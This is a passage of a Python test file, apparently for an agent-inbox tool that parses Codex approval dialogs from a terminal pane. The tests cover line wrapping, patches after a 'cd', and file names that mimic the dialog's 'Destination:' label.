    assert sum(line.startswith("  Destination: /") for line in drawn) == one_line
    assert drawn.count("  Destination:") == len(files) - one_line and max(map(len, drawn)) <= 110 - 2
    if len(work) == 76:                                              # the line that ends at the dialog's margin
        assert max(map(len, drawn)) == 110 - 2 == len(f"  Destination: {work}/{files[0]}")
    asked = rounds(ctx, 2).asked
    assert (asked.call_id, asked.kind, asked.files) == (APPROVAL_CALL + "call_a", "edits", files)
    run(ctx.engine.tick())
    item = get_item(ctx.db, ID)
    assert item["state"] == "open" and item["marks"]["needs_pane"] is None
    assert ctx.pinative.unread_sessions(CTX_NOW + 600) == []


def test_a_patch_after_cd_is_read_as_nothing_no_item_and_health_says_so(tmp_path, caplog):
    """Codex draws the edits dialog for `cd sub && apply_patch ...` (captured, `tie_cd`). It is no patch that the
    reader reads, since its item would show the patch and not the `cd`; and its dialog is no command's. So it is
    no question at all: no item, and the session in Health."""
    ctx, pane = reader(tmp_path, ("call_a", {"cmd": "cd sub && " + patch("made-up-z.txt")}))
    pane.lines = list(APPROVALS["screens"]["tie_cd/open"]["lines"])
    with caplog.at_level(logging.INFO, logger="agent_inbox"):
        assert rounds(ctx, 3) == unknown("screen-unfit")
    said = [record.getMessage() for record in caplog.records if "codexnative.dialog_unseen" in record.getMessage()]
    assert len(said) == 1 and "match" in said[0]
    run(ctx.engine.tick())
    assert get_item(ctx.db, ID) is None and pane.keys == []
    assert ctx.pinative.unread_sessions(CTX_NOW + pinative.DIALOG_UNREAD_AFTER_S) == [
        {"session_id": SID, "host": "hera", "cause": "dialog_unread", "since": CTX_NOW}]


def test_a_patch_of_a_file_whose_name_holds_the_dialogs_label_is_its_own_or_no_item_at_all(tmp_path, caplog):
    """Such a file's line is drawn as two files' where the pane breaks it before the label: then the dialog is
    not its call's, and with no other call waiting it is no call's. Drawn whole it is its own."""
    ctx, pane = reader(tmp_path, ("call_a", {"cmd": patch(LABEL)}), work=SHORT)
    assert f"  Destination: {SHORT}/{LABEL}" in pane.shown()
    assert rounds(ctx, 2).asked.files == (LABEL,)
    broken = "/home/dev/" + "w" * 66
    ctx, pane = reader(tmp_path / "broken", ("call_a", {"cmd": patch(LABEL)}), work=broken)
    assert [line for line in pane.shown() if "Destination:" in line] == [
        f"  Destination: {broken}/made-up-x", "  Destination: /made-up-y/made-up-z.txt"]
    with caplog.at_level(logging.INFO, logger="agent_inbox"):
        assert rounds(ctx, 3) == unknown("screen-unfit")
    said = [record.getMessage() for record in caplog.records if "codexnative.dialog_unseen" in record.getMessage()]
    assert len(said) == 1 and "match" in said[0] and "made-up" not in said[0]
    run(ctx.engine.tick())
    assert get_item(ctx.db, ID) is None and pane.keys == []
    assert ctx.pinative.unread_sessions(CTX_NOW + pinative.DIALOG_UNREAD_AFTER_S) == [
        {"session_id": SID, "host": "hera", "cause": "dialog_unread", "since": CTX_NOW}]
